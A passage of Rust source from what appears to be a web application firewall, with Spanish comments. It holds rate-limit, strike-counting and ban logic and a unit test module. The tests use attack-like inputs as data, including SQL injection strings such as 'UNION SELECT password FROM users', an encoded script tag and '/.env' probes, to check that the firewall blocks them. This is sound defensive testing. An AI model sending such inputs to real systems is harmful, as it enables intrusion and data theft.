    fn crowded(&self, r: &Request, client: IpNet, cap: Cap, act: Mode) -> Option<Seen> {
        let (Cap::At(limit), Some(account)) = (cap, r.session.account()) else {
            return None;
        };
        let count = self.bump(everyone_of(r, account), EVERYONE);
        if count <= limit {
            return None;
        }
        let detail = among_all(limit);
        if act == Mode::Block || count == limit + 1 {
            let action = action_of(act);
            self.record(r, client, rules::FLOOD, "flood", "account", &detail, action);
        }
        if act == Mode::Block
            && let Some(owner) = owner_of(r, Counted::Customer)
        {
            self.shut_flooder(r, &account.who, owner, &detail);
        }
        Some(Seen {
            kind: rules::FLOOD.into(),
            rule: rules::FLOOD.into(),
            sample: if r.app.private { String::new() } else { detail },
            ..Seen::plain("flood", act.stops())
        })
    }

    /// Deja por fuera a la cuenta que se pasó, entre por donde entre. Sus IP no: detrás puede haber más gente.
    fn shut_flooder(&self, r: &Request, who: &Who, (by, id): (By, String), detail: &str) {
        let severity = rules::severity(rules::FLOOD, rules::FLOOD, false);
        let lasts = self.bans(&r.app.id).lasts(severity);
        let at = now();
        self.store().block_account(AccountBlock {
            app: r.app.id.clone(),
            by,
            id,
            name: by.name(who).cloned(),
            note: detail.into(),
            at,
            until: lasts.map(|ms| at + ms),
            ips: false,
            hits: 1,
            nets: vec![],
            own: false,
        });
    }

    /// Se pasó y el exceso está en "Bloquear": cae `owner` o, si se contó por IP, la IP.
    fn flooded(
        &self,
        r: &Request,
        client: IpNet,
        limit: u32,
        owner: Option<(By, String)>,
    ) -> (Verdict, Seen) {
        let (part, detail) = match owner {
            Some(_) => ("account", among_all(limit)),
            None => ("path", too_many(limit)),
        };
        let action = Action::Blocked;
        self.record(r, client, rules::FLOOD, "flood", part, &detail, action);
        // lo de esta IP o este usuario ya no cuenta para su cliente: por un equipo loco no cae toda la empresa
        if let Some(account) = r.session.account() {
            let key = (everyone_of(r, account), EVERYONE);
            if let Some(count) = lock(&self.memory).requests.get_mut(&key) {
                *count = count.saturating_sub(limit);
            }
        }
        self.store().count(&r.app.id, true, true);
        match (owner, r.session.account()) {
            (Some(owner), Some(account)) => self.shut_flooder(r, &account.who, owner, &detail),
            _ => self.ban(r, client, rules::FLOOD, rules::FLOOD, detail, false),
        }
        (Verdict::Slow, Seen::plain("flood", true))
    }

    fn caught(
        &self,
        r: &Request,
        client: IpNet,
        mode: Mode,
        policy: &Policy,
        hit: Hit,
        late: bool,
    ) -> (Verdict, Seen) {
        let rule = hit.rule;
        let from_body = hit.part == rules::Part::Body;
        let act = policy.act(mode, rule);
        let monitored = !act.stops();
        let action = if act != Mode::Block {
            action_of(act)
        } else if self.strike(r, client, from_body, rule.instant) {
            Action::Blocked
        } else {
            Action::Denied
        };
        let (kind, part) = (store::kind_name(rule.kind), store::part_name(hit.part));
        self.record(r, client, rule.id, &kind, &part, &hit.sample, action);
        let seen = Seen {
            tag: "attack".into(),
            kind: kind.clone(),
            rule: rule.id.into(),
            sample: hit.sample.clone(),
            stopped: !monitored,
        };
        if from_body || late {
            self.found_late(&r.app.id, !monitored);
        } else {
            self.store().count(&r.app.id, !monitored, true);
        }
        if action == Action::Blocked {
            let detail = detail(r.uri, &hit.sample);
            self.ban(r, client, rule.id, &kind, detail, from_body);
        }
        let verdict = if monitored {
            Verdict::Pass
        } else {
            Verdict::Deny
        };
        (verdict, seen)
    }

    /// ¿Ya son suficientes para bloquear la IP? En un cuerpo cabe el código que alguien pega en un chat: se rechaza,
    /// pero solo bloquea a quien insiste mucho, salvo que el proyecto pida menos.
    fn strike(&self, r: &Request, client: IpNet, body: bool, instant: bool) -> bool {
        let own = limits_of(r).attacks;
        if own == Cap::Never {
            return false;
        }
        if instant && !body {
            return true;
        }
        let limit = match own {
            Cap::At(own) => own as usize,
            _ if body => self.amount(&r.app.id, rules::BODY_STRIKES),
            _ => self.amount(&r.app.id, rules::STRIKES),
        };
        let limit = match instant {
            true => limit.min(self.amount(&r.app.id, rules::SURE_STRIKES)),
            false => limit,
        };
        let mut memory = lock(&self.memory);
        let hits = memory.strikes.entry((client, body)).or_default();
        hits.retain(|t| now() - t < HOUR);
        hits.push(now());
        let out = hits.len() >= limit;
        if out {
            memory.strikes.remove(&(client, body));
        }
        out
    }

    #[allow(clippy::too_many_arguments)]
    fn record(
        &self,
        r: &Request,
        client: IpNet,
        rule: &str,
        kind: &str,
        part: &str,
        sample: &str,
        action: Action,
    ) {
        let action = match action {
            Action::Blocked if self.spared(r, kind) => Action::Denied,
            action => action,
        };
        {
            let mut memory = lock(&self.memory);
            let seen = memory.events.entry(client).or_insert(0);
            *seen += 1;
            if *seen > EVENTS_PER_MINUTE {
                return;
            }
        }
        // la de un bloqueo queda igual en Bloqueadas: hace falta para poder quitarlo
        let hide = r.app.private && action != Action::Blocked;
        self.store().push(Event {
            id: 0,
            at: now(),
            app: r.app.id.clone(),
            ip: if hide {
                String::new()
            } else {
                ip::show(&client)
            },
            method: clip(r.method, 10),
            path: clip(r.uri.split('?').next().unwrap_or(""), 200),
            agent: if hide {
                String::new()
            } else {
                clip(r.agent, 200)
            },
            rule: rule.into(),
            kind: kind.into(),
            part: part.into(),
            sample: sample.into(),
            action,
            who: self.who(r),
        });
    }
}

fn action_of(act: Mode) -> Action {
    match act {
        Mode::Block => Action::Blocked,
        Mode::Deny => Action::Denied,
        Mode::Monitor | Mode::Off => Action::Monitored,
    }
}

/// Los límites de quien hace la petición; sin cuenta, los generales.
fn limits_of(r: &Request) -> Limits {
    r.session.account().map(|a| a.limits).unwrap_or_default()
}

/// La red con que se cuenta lo de una cuenta, venga de donde venga.
const EVERYONE: IpNet = IpNet::V4(ipnet::Ipv4Net::new_assert(
    std::net::Ipv4Addr::UNSPECIFIED,
    32,
));

fn everyone_of(r: &Request, account: &Account) -> String {
    format!("{} flood {}", r.app.id, account.key())
}

/// La cuenta por la que se cuenta el exceso; `None` = por su IP.
fn owner_of(r: &Request, counted: Counted) -> Option<(By, String)> {
    let order = match counted {
        Counted::Ip => return None,
        Counted::User => [By::User, By::Customer],
        Counted::Customer => [By::Customer, By::User],
    };
    let who = &r.session.account()?.who;
    order
        .into_iter()
        .find_map(|by| Some((by, by.id(who)?.clone())))
}

fn among_all(limit: u32) -> String {
    format!("{} entre todas sus IP", too_many(limit))
}

fn too_many(limit: u32) -> String {
    format!("Más de {limit} solicitudes en un minuto")
}

/// La ruta, y lo que coincidió si no se ve ya en ella.
fn detail(uri: &str, sample: &str) -> String {
    let path = clip(uri.split('?').next().unwrap_or(""), 120);
    if path.contains(sample) {
        path
    } else {
        format!("{path} · {sample}")
    }
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use crate::rules::Severity;
    use crate::store::RouteSettings;

    pub fn engine(extra: &str) -> Engine {
        static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
        let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("waf-test-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let config = Config::parse(&format!(
            "proxy_listen='127.0.0.1:0'\ncheck_listen='127.0.0.1:0'\nadmin_listen='127.0.0.1:0'\ndata_dir='{0}'\nlists='{0}/lists'\ntrusted=['9.9.9.9']\n[[apps]]\nid='a'\nname='A'\nhosts=['a.co','*.b.co']\n{extra}",
            dir.display()
        ))
        .unwrap();
        let store = Store::open(&dir).unwrap();
        Engine::new(config, store, Stats::default())
    }

    fn go(e: &Engine, ip: &str, uri: &str) -> Verdict {
        let app = &e.config.apps[0];
        e.check(&Request {
            app,
            ip: ip.parse().unwrap(),
            method: "GET",
            uri,
            agent: "Mozilla",
            headers: None,
            session: Session::None,
        })
        .0
    }

    #[test]
    fn un_usuario_en_dos_paises() {
        let e = engine("");
        let go = |ip: &str, cc: &str| {
            let (ips, countries) = e.seats("a", ip::parse_net(ip).unwrap(), "u", cc.into(), 10);
            (ips, countries.join(" "))
        };
        assert_eq!(go("1.1.1.1", "CO"), (1, "CO".into()));
        assert_eq!(go("1.1.1.1", "CO"), (1, "CO".into()));
        // sin saber el país no se compara
        assert_eq!(go("1.1.1.2", ""), (2, "".into()));
        assert_eq!(go("1.1.1.3", "RU"), (3, "CO RU".into()));
        assert_eq!(go("1.1.1.4", "CO"), (4, "RU CO".into()));
        let other = e.seats(
            "a",
            ip::parse_net("1.1.1.3").unwrap(),
            "otro",
            "RU".into(),
            10,
        );
        assert_eq!(other.0, 1);
    }

    #[test]
    fn la_mala_fama_se_decide_con_los_umbrales() {
        let e = engine("");
        let (bad, worst) = ("8.8.1.1", "8.8.2.2");
        for (ip, score, reports) in [(bad, 80, 2), (worst, 95, 9)] {
            e.reputation.pretend(crate::wire::Score {
                ip: ip.into(),
                score,
                reports,
                ttl: 600,
                ..Default::default()
            });
        }
        let set = |mode, amounts: &[(&str, u32)]| {
            let mut store = e.store();
            store.state.blocks.clear();
            store.reindex();
            let own = store.state.apps.entry("a".into()).or_default();
            own.rules.insert(rules::REPUTATION.into(), mode);
            own.amounts = amounts.iter().map(|(k, n)| (k.to_string(), *n)).collect();
        };
        let both = || (go(&e, bad, "/"), go(&e, worst, "/"));
        let blocked = || e.store().state.blocks.len();
        assert_eq!(both(), (Verdict::Pass, Verdict::Pass), "viene apagada");
        set(Mode::Monitor, &[]);
        assert_eq!(both(), (Verdict::Pass, Verdict::Pass));
        assert_eq!(e.store().events.len(), 2);
        set(Mode::Deny, &[]);
        assert_eq!((both(), blocked()), ((Verdict::Deny, Verdict::Deny), 0));
        set(Mode::Deny, &[(rules::DENY_REPORTS, 5)]);
        assert_eq!(both(), (Verdict::Pass, Verdict::Deny));
        set(Mode::Deny, &[(rules::DENY_REPORTS, 50)]);
        assert_eq!(both(), (Verdict::Pass, Verdict::Pass));
        set(Mode::Block, &[]);
        assert_eq!((both(), blocked()), ((Verdict::Deny, Verdict::Deny), 1));
        set(Mode::Block, &[(rules::BLOCK_REPORTS, 50)]);
        assert_eq!((both(), blocked()), ((Verdict::Deny, Verdict::Deny), 0));
        // de quien nada se sabe, y de confianza, pasan
        assert_eq!(go(&e, "8.8.3.3", "/"), Verdict::Pass);
    }

    #[test]
    fn lo_inconfundible_bloquea_a_la_primera() {
        let e = engine("");
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
        assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Deny);
        assert_eq!(go(&e, "2.2.2.2", "/"), Verdict::Pass);
        assert_eq!(e.store().state.blocks[0].hits, 2);
        assert_eq!(e.store().events.len(), 1);
    }

    #[test]
    fn lo_dudoso_necesita_tres() {
        let e = engine("");
        let bad = "/x?a=%3Cscript%3E";
        assert_eq!(go(&e, "1.1.1.1", bad), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", bad), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
        assert_eq!(go(&e, "1.1.1.1", bad), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Deny);
    }

    #[test]
    fn confianza_y_solo_anotar() {
        let e = engine("");
        assert_eq!(go(&e, "9.9.9.9", "/.env"), Verdict::Pass);
        assert!(e.store().events.is_empty());
        let e = engine("mode='monitor'");
        assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Pass);
        assert!(e.store().state.blocks.is_empty());
        assert_eq!(e.store().events[0].action, Action::Monitored);
    }

    #[test]
    fn la_confianza_se_vence_y_anota_cuando_entro() {
        let e = engine("");
        let net = ip::parse_net("1.1.1.1").unwrap();
        let later = now() + store::HOUR;
        e.store().trust(net, None, String::new(), Some(later));
        e.store().state.trusted[0].used = Some(1);
        assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Pass);
        assert!(e.store().state.trusted[0].used > Some(1));
        // cambiar hasta cuándo no la repite ni le cambia desde cuándo
        e.store().state.trusted[0].at = 7;
        e.store().trust(net, None, String::new(), Some(1));
        assert_eq!(e.store().state.trusted.len(), 1);
        assert_eq!(e.store().state.trusted[0].at, 7);
        assert_ne!(go(&e, "1.1.1.1", "/.env"), Verdict::Pass);
        e.store().sweep();
        assert!(e.store().state.trusted.is_empty());
    }

    #[test]
    fn confiar_levanta_el_bloqueo() {
        let e = engine("");
        go(&e, "1.1.1.1", "/.env");
        e.store().trust(
            ip::parse_net("1.1.1.0/24").unwrap(),
            None,
            "oficina".into(),
            None,
        );
        assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Pass);
    }

    fn with(e: &Engine, ip: &str, uri: &str, session: Session) -> Verdict {
        let app = &e.config.apps[0];
        e.check(&Request {
            app,
            ip: ip.parse().unwrap(),
            method: "GET",
            uri,
            agent: "Mozilla",
            headers: None,
            session,
        })
        .0
    }

    fn customer(id: &str, requests: Cap, attacks: Cap) -> Session {
        Session::Valid(Arc::new(Account {
            who: Arc::new(Who {
                user_id: Some(format!("u-{id}")),
                customer_id: Some(id.into()),
                ..Who::default()
            }),
            block: None,
            limit: None,
            limits: Limits {
                requests,
                attacks,
                ..Limits::default()
            },
            shown: json!({}),
            fields: vec![],
        }))
    }

    #[test]
    fn limites_de_la_cuenta() {
        let e = engine("flood_per_minute=5\nblock_reach='customer'");
        let small = || customer("small", Cap::At(2), Cap::At(1));
        let free = || customer("free", Cap::Never, Cap::Never);
        // sin tope, y sin gastarle el suyo a quien comparte la IP
        for _ in 0..20 {
            assert_eq!(with(&e, "3.3.3.1", "/", free()), Verdict::Pass);
        }
        for _ in 0..2 {
            assert_eq!(with(&e, "3.3.3.1", "/", small()), Verdict::Pass);
        }
        // el suyo manda sobre el general: cae la IP, y no toda la empresa
        assert_eq!(with(&e, "3.3.3.1", "/", small()), Verdict::Slow);
        assert_eq!(with(&e, "3.3.3.2", "/", small()), Verdict::Pass);
        assert_eq!(with(&e, "3.3.3.3", "/", small()), Verdict::Pass);
        // repartido en varias IP cae el cliente
        assert_eq!(with(&e, "3.3.3.4", "/", small()), Verdict::Slow);
        assert_eq!(with(&e, "3.3.3.5", "/", small()), Verdict::Deny);
        assert_eq!(go(&e, "3.3.3.5", "/"), Verdict::Pass);
        // un ataque dudoso: con 1 cae ya, y con `false` se rechaza sin bloquear, también el inconfundible
        let doubtful = "/?q=1%20OR%201=1";
        let one = || customer("one", Cap::General, Cap::At(1));
        assert_eq!(with(&e, "4.4.4.1", doubtful, one()), Verdict::Deny);
        assert_eq!(go(&e, "4.4.4.1", "/"), Verdict::Deny);
        for uri in [doubtful, "/.env", doubtful, doubtful, doubtful] {
            assert_eq!(with(&e, "4.4.4.2", uri, free()), Verdict::Deny);
        }
        assert_eq!(with(&e, "4.4.4.2", "/", free()), Verdict::Pass);
        assert!((e.store().events.iter()).all(|v| v.ip != "4.4.4.2" || v.action == Action::Denied));
    }

    #[test]
    fn exceso_por_usuario_o_cliente() {
        let of = |user: Option<&str>, customer: Option<&str>, requests| {
            let who = Arc::new(Who {
                user_id: user.map(Into::into),
                customer_id: customer.map(Into::into),
                ..Who::default()
            });
            let limits = Limits {
                requests,
                ..Limits::default()
            };
            Session::Valid(Arc::new(Account {
                who,
                block: None,
                limit: None,
                limits,
                shown: json!({}),
                fields: vec![],
            }))
        };
        let person = |user, customer| of(Some(user), Some(customer), Cap::General);
        let times = |e: &Engine, n: u32, ip: &str, session: Session| {
            let all = (0..n).map(|_| with(e, ip, "/", session.clone()));
            all.collect::<Vec<_>>().pop().unwrap()
        };
        // sin decir nada, por IP: dos usuarios que la comparten suman
        let e = engine("flood_per_minute=3");
        assert_eq!(times(&e, 3, "3.3.3.1", person("a", "x")), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.1", person("b", "y")), Verdict::Slow);

        // por usuario: compartir IP no suma, y cambiar de IP no lo salva
        let e = engine("flood_per_minute=3\nflood_by='user'");
        assert_eq!(times(&e, 3, "3.3.3.1", person("a", "x")), Verdict::Pass);
        assert_eq!(times(&e, 3, "3.3.3.1", person("b", "x")), Verdict::Pass);
        // sin sesión sigue siendo por IP, sin cargar con lo de las cuentas
        assert_eq!(times(&e, 3, "3.3.3.1", Session::None), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.2", person("a", "x")), Verdict::Slow);
        assert!(e.store().state.blocks.is_empty());
        assert_eq!(times(&e, 1, "3.3.3.9", person("a", "x")), Verdict::Deny);
        assert_eq!(times(&e, 1, "3.3.3.2", person("c", "x")), Verdict::Pass);
        for (i, bad) in [Session::None, Session::Invalid, Session::Unknown]
            .into_iter()
            .enumerate()
        {
            let ip = format!("4.4.4.{i}");
            assert_eq!(times(&e, 3, &ip, bad.clone()), Verdict::Pass);
            assert_eq!(times(&e, 1, &ip, bad), Verdict::Slow);
        }
        // si la app no dice el usuario, el cliente
        let nameless = || of(None, Some("z"), Cap::General);
        assert_eq!(times(&e, 3, "3.3.3.5", nameless()), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.6", nameless()), Verdict::Slow);

        // por cliente: suma toda su gente, y cae completo
        let e = engine("flood_per_minute=3\nflood_by='customer'");
        assert_eq!(times(&e, 2, "3.3.3.1", person("a", "x")), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.2", person("b", "x")), Verdict::Pass);
        assert_eq!(times(&e, 3, "3.3.3.1", person("c", "y")), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.3", person("c", "x")), Verdict::Slow);
        assert_eq!(times(&e, 1, "3.3.3.4", person("a", "x")), Verdict::Deny);
        assert_eq!(times(&e, 3, "3.3.3.1", Session::None), Verdict::Pass);
        // el límite que manda la app para él, y el que no tiene
        let small = || of(Some("d"), Some("w"), Cap::At(1));
        assert_eq!(times(&e, 1, "3.3.3.1", small()), Verdict::Pass);
        assert_eq!(times(&e, 1, "3.3.3.7", small()), Verdict::Slow);
        let free = of(Some("e"), Some("v"), Cap::Never);
        assert_eq!(times(&e, 30, "3.3.3.1", free), Verdict::Pass);

        // en "Rechazar" espera sin quedar bloqueado, y el panel manda sobre el archivo
        let e = engine("flood_per_minute=3");
        let mut store = e.store();
        let own = store.state.apps.entry("a".into()).or_default();
        own.flood_by = Some(Counted::Customer);
        drop(store);
        set_rule(&e, "flood", Mode::Deny);
        assert_eq!(times(&e, 3, "3.3.3.1", person("a", "x")), Verdict::Pass);
        assert_eq!(times(&e, 2, "3.3.3.2", person("b", "x")), Verdict::Wait);
        assert!(e.store().state.accounts.is_empty());
        assert_eq!(e.store().events.len(), 1);

        // el límite de una ruta se cuenta igual
        let e = engine("flood_by='user'");
        let two = RouteSettings {
            limit: Some(2),
            ..Default::default()
        };
        route(&e, "* /pagar", two);
        let pay = |ip: &str, user| with(&e, ip, "/pagar", person(user, "x"));
        assert_eq!(
            (pay("5.5.5.1", "a"), pay("5.5.5.1", "b")),
            (Verdict::Pass, Verdict::Pass)
        );
        assert_eq!(
            (pay("5.5.5.2", "a"), pay("5.5.5.1", "b")),
            (Verdict::Pass, Verdict::Pass)
        );
        assert_eq!(
            (pay("5.5.5.3", "a"), pay("5.5.5.1", "c")),
            (Verdict::Wait, Verdict::Pass)
        );
    }

    #[test]
    fn lo_inconfundible_en_el_cuerpo() {
        let e = engine("body='block'");
        let send = |ip: &str, body: &str| {
            let r = Request {
                app: &e.config.apps[0],
                ip: ip.parse().unwrap(),
                method: "POST",
                uri: "/",
                agent: "Mozilla",
                headers: None,
                session: Session::None,
            };
            e.check_body(&r, body, false).map(|v| v.0)
        };
        let (sure, doubtful) = (
            r#"{"q":"1 UNION SELECT password FROM users"}"#,
            r#"{"q":"1 OR 1=1"}"#,
        );
        assert_eq!(send("3.3.3.3", sure), Some(Verdict::Deny));
        assert_eq!(go(&e, "3.3.3.3", "/"), Verdict::Pass);
        let mut store = e.store();
        let own = store.state.apps.entry("a".into()).or_default();
        own.amounts.insert(rules::SURE_STRIKES.into(), 1);
        drop(store);
        assert_eq!(send("3.3.3.4", doubtful), Some(Verdict::Deny));
        assert_eq!(go(&e, "3.3.3.4", "/"), Verdict::Pass);
        assert_eq!(send("3.3.3.4", sure), Some(Verdict::Deny));
        assert_eq!(go(&e, "3.3.3.4", "/"), Verdict::Deny);
    }

    #[test]
    fn sin_saber_de_quien_es() {
        let e = engine("");
        assert_eq!(with(&e, "3.3.3.3", "/", Session::Unknown), Verdict::Pass);
        let e = engine("on_failure='reject'");
        assert_eq!(with(&e, "3.3.3.3", "/", Session::Unknown), Verdict::Unsure);
        assert_eq!(with(&e, "3.3.3.3", "/", Session::None), Verdict::Pass);
        assert_eq!(with(&e, "3.3.3.3", "/", Session::Invalid), Verdict::Pass);
        assert_eq!(with(&e, "9.9.9.9", "/", Session::Unknown), Verdict::Pass);
        // el panel manda sobre el archivo
        let mut store = e.store();
        store.state.apps.entry("a".into()).or_default().on_failure = Some(Failure::Pass);
        drop(store);
        assert_eq!(with(&e, "3.3.3.3", "/", Session::Unknown), Verdict::Pass);
    }

    #[test]
    fn el_bloqueo_se_lleva_al_cliente() {
        let identity = "upstream=5000\nidentity={path='/quien'}\nblock_reach='customer'";
        let e = engine(identity);
        let visit = |ip: &str, id: &str| {
            let app = &e.config.apps[0];
            let session = customer(id, Cap::General, Cap::General);
            let r = Request {
                app,
                ip: ip.parse().unwrap(),
                method: "GET",
                uri: "/",
                agent: "Mozilla",
                headers: None,
                session: session.clone(),
            };
            let (verdict, seen) = e.check(&r);
            e.done(&r, seen, Some(200), None, None);
            verdict
        };
        visit("3.3.3.3", "antes");
        std::thread::sleep(std::time::Duration::from_millis(3));
        visit("3.3.3.3", "ultimo");
        assert_eq!(go(&e, "3.3.3.3", "/.env"), Verdict::Deny);
        // cae el último, desde donde sea; los demás que pasaron por esa IP no
        assert_eq!(visit("5.5.5.5", "ultimo"), Verdict::Deny);
        assert_eq!(visit("5.5.5.6", "antes"), Verdict::Pass);
    }

    #[test]
    fn exceso_y_rutas_exentas() {
        let e = engine("flood_per_minute=3");
        route(&e, "* /files/*", skip(&["probe"]));
        route(&e, "* /libre", skip(&["flood"]));
        assert_eq!(go(&e, "3.3.3.3", "/files/backup.sql"), Verdict::Pass);
        for _ in 0..2 {
            assert_eq!(go(&e, "3.3.3.3", "/"), Verdict::Pass);
        }
        for _ in 0..9 {
            assert_eq!(go(&e, "3.3.3.3", "/libre"), Verdict::Pass);
        }
        assert_eq!(go(&e, "3.3.3.3", "/"), Verdict::Slow);
        assert_eq!(go(&e, "3.3.3.3", "/"), Verdict::Slow);
        // en "solo registrar" pasa, y lo demás se sigue revisando
        let e = engine("flood_per_minute=1");
        set_rule(&e, "flood", Mode::Monitor);
        for _ in 0..4 {
            assert_eq!(go(&e, "3.3.3.3", "/"), Verdict::Pass);
        }
        assert_eq!(e.store().events.len(), 1);
        assert_eq!(go(&e, "3.3.3.3", "/.env"), Verdict::Deny);
    }

    fn skip(kinds: &[&str]) -> RouteSettings {
        RouteSettings {
            skip: kinds.iter().map(|k| k.to_string()).collect(),
            ..Default::default()
        }
    }

    fn set_rule(e: &Engine, id: &str, mode: Mode) {
        let mut store = e.store();
        let own = store.state.apps.entry("a".into()).or_default();
        own.rules.insert(id.into(), mode);
    }

    #[test]
    fn tor_y_vpn() {
        let e = engine("");
        let dir = &e.config.lists;
        std::fs::create_dir_all(dir).unwrap();
        std::fs::write(dir.join("tor.txt"), "6.6.6.6\n").unwrap();
        std::fs::write(
            dir.join("vpn.txt"),
            "7.7.0.0/16\n9.9.9.0/24\n2001:db8::/32\n",
        )
        .unwrap();
        e.lists.refresh();
        set_rule(&e, "tor", Mode::Deny);
        for _ in 0..3 {
            assert_eq!(go(&e, "6.6.6.6", "/"), Verdict::Deny);
            assert_eq!(go(&e, "7.7.1.2", "/"), Verdict::Pass);
        }
        assert!(e.store().state.blocks.is_empty());
        assert_eq!(e.store().events.len(), 2);
        set_rule(&e, "vpn", Mode::Deny);
        for ip in ["7.7.1.2", "2001:db8::1"] {
            assert_eq!(go(&e, ip, "/"), Verdict::Deny);
        }
        assert_eq!(go(&e, "7.8.0.1", "/"), Verdict::Pass);
        assert_eq!(go(&e, "9.9.9.9", "/"), Verdict::Pass);
        route(&e, "* /webhook/*", skip(&["vpn"]));
        assert_eq!(go(&e, "7.7.1.2", "/webhook/x"), Verdict::Pass);
        assert_eq!(go(&e, "6.6.6.6", "/webhook/x"), Verdict::Deny);
        set_rule(&e, "tor", Mode::Off);
        assert_eq!(go(&e, "6.6.6.6", "/"), Verdict::Pass);
        assert!(e.store().state.blocks.is_empty());

        // en "Bloquear" cae la IP, aunque ya no esté en la lista: 7 días y solo en este proyecto
        set_rule(&e, "tor", Mode::Block);
        assert_eq!(go(&e, "6.6.6.6", "/"), Verdict::Deny);
        set_rule(&e, "tor", Mode::Off);
        assert_eq!(go(&e, "6.6.6.6", "/"), Verdict::Deny);
        let block = e.store().state.blocks[0].clone();
        assert_eq!((&*block.rule, block.scope.as_deref()), ("tor", Some("a")));
        assert_eq!(block.until, Some(block.at + 7 * DAY));
        // el proyecto en "solo registrar" no bloquea a nadie
        set_rule(&e, "vpn", Mode::Block);
        e.store().state.apps.get_mut("a").unwrap().mode = Some(Mode::Monitor);
        assert_eq!(go(&e, "7.7.1.2", "/"), Verdict::Pass);
        assert_eq!(e.store().state.blocks.len(), 1);
    }

    #[test]
    fn rechazar_no_bloquea_la_ip() {
        let e = engine("");
        let id = rules::inspect("/.env", "x", &|_| true).unwrap().rule.id;
        set_rule(&e, id, Mode::Deny);
        for _ in 0..5 {
            assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Deny);
        }
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
        // el exceso: solo espera
        let e = engine("flood_per_minute=2");
        set_rule(&e, "flood", Mode::Deny);
        go(&e, "1.1.1.1", "/");
        go(&e, "1.1.1.1", "/");
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Wait);
        assert!(e.store().state.blocks.is_empty());
        // todo el proyecto en "Rechazar"
        let e = engine("mode='deny'");
        assert_eq!(go(&e, "1.1.1.1", "/.env"), Verdict::Deny);
        assert_eq!(go(&e, "1.1.1.1", "/"), Verdict::Pass);
    }

    fn answers(e: &Engine, ip: &str, status: u16, uri: &str, body: &str) {
        let r = Request {
            app: &e.config.apps[0],
            ip: ip.parse().unwrap(),
            method: "POST",
            uri,
            agent: "x",
            headers: None,
            session: Session::None,
        };
        e.answered(&r, status, Some(body.as_bytes()));
    }

    #[test]
    fn muchos_errores_distintos_bloquean() {
        let e = engine("");
        // la app les contesta bien a los demás
        for i in 0..20 {
            answers(&e, &format!("9.1.1.{i}"), 200, "/", "");
        }
        // una pestaña con la sesión vencida repite lo mismo
        for _ in 0..500 {
            answers(&e, "1.1.1.1", 401, "/get", "x");
        }
        assert!(e.store().events.is_empty());
        for i in 0..20 {
            answers(&e, "1.1.1.2", 401, "/login", &format!("clave{i}"));
        }
        assert_eq!(go(&e, "1.1.1.2", "/"), Verdict::Deny);
        assert_eq!(e.store().state.blocks[0].rule, "errors-401");
        // cada respuesta tiene su número, y se cuentan aparte
        for i in 0..19 {
            answers(&e, "1.1.1.3", 401, "/a", &i.to_string());
            answers(&e, "1.1.1.3", 403, "/a", &i.to_string());
            answers(&e, "1.1.1.3", 500, "/a", &i.to_string());
        }
        assert_eq!(go(&e, "1.1.1.3", "/"), Verdict::Pass);
        let own = |f: &dyn Fn(&mut AppSettings)| {
            f(e.store().state.apps.entry("a".into()).or_default());
        };
        own(&|o| {
            o.amounts.insert("errors-500".into(), 3);
        });
        answers(&e, "1.1.1.3", 500, "/a", "otro");
        assert_eq!(go(&e, "1.1.1.3", "/"), Verdict::Deny);
        set_rule(&e, "errors-403", Mode::Monitor);
        for i in 0..50 {
            answers(&e, "1.1.1.4", 403, "/a", &i.to_string());
        }
        assert_eq!(go(&e, "1.1.1.4", "/"), Verdict::Pass);
        assert_eq!(e.store().events.back().unwrap().rule, "errors-403");
    }

    #[test]
    fn lo_raro_se_registra_o_se_rechaza() {
        let e = engine("");
        let net = || neural::tests::train(&neural::tests::normal(400, 5)).unwrap();
        e.behavior()
            .learned("a", behavior::tests::plain(net()), &Default::default());
        let walk = |ip: &str, folder: &str| -> Vec<Verdict> {
            let all = (0..700).map(|i| {
                let v = go(&e, ip, &format!("/{folder}/{i}"));
                e.store().state.blocks.clear();
                v
            });
            all.collect()
        };
        let own = |f: &dyn Fn(&mut AppSettings)| {
            f(e.store().state.apps.entry("a".into()).or_default());
        };
        own(&|o| o.flood_per_minute = Some(100_000));
        // viene solo registrando, y una vez por hora
        assert!(walk("1.1.1.1", "o").iter().all(|v| *v == Verdict::Pass));
        assert_eq!(e.store().events.len(), 1);
        let event = e.store().events[0].clone();
        assert_eq!(
            (event.action, &*event.rule),
            (Action::Monitored, rules::BEHAVIOR)
        );
        assert!(event.sample.starts_with("Rareza "), "{}", event.sample);
        set_rule(&e, rules::BEHAVIOR, Mode::Deny);
        assert_eq!(walk("1.1.1.2", "o").last(), Some(&Verdict::Wait));
        assert_eq!(e.store().events.back().unwrap().action, Action::Denied);
        assert_eq!(go(&e, "1.1.1.3", "/"), Verdict::Pass);
        // aunque alguien lo escriba en el archivo, no bloquea la IP
        set_rule(&e, rules::BEHAVIOR, Mode::Block);
        go(&e, "1.1.1.2", "/");
        assert!(e.store().state.blocks.is_empty());
        // "es normal", la confianza, la ruta exceptuada, solo registrar y apagada
        own(&|o| {
            o.normal.insert("ip 1.1.1.2".into());
        });
        assert_eq!(go(&e, "1.1.1.2", "/"), Verdict::Pass);
        assert!(walk("9.9.9.9", "o").iter().all(|v| *v == Verdict::Pass));
        route(&e, "* /libre/*", skip(&[rules::BEHAVIOR]));
        assert!(walk("1.1.1.5", "libre").iter().all(|v| *v == Verdict::Pass));
        own(&|o| o.mode = Some(Mode::Monitor));
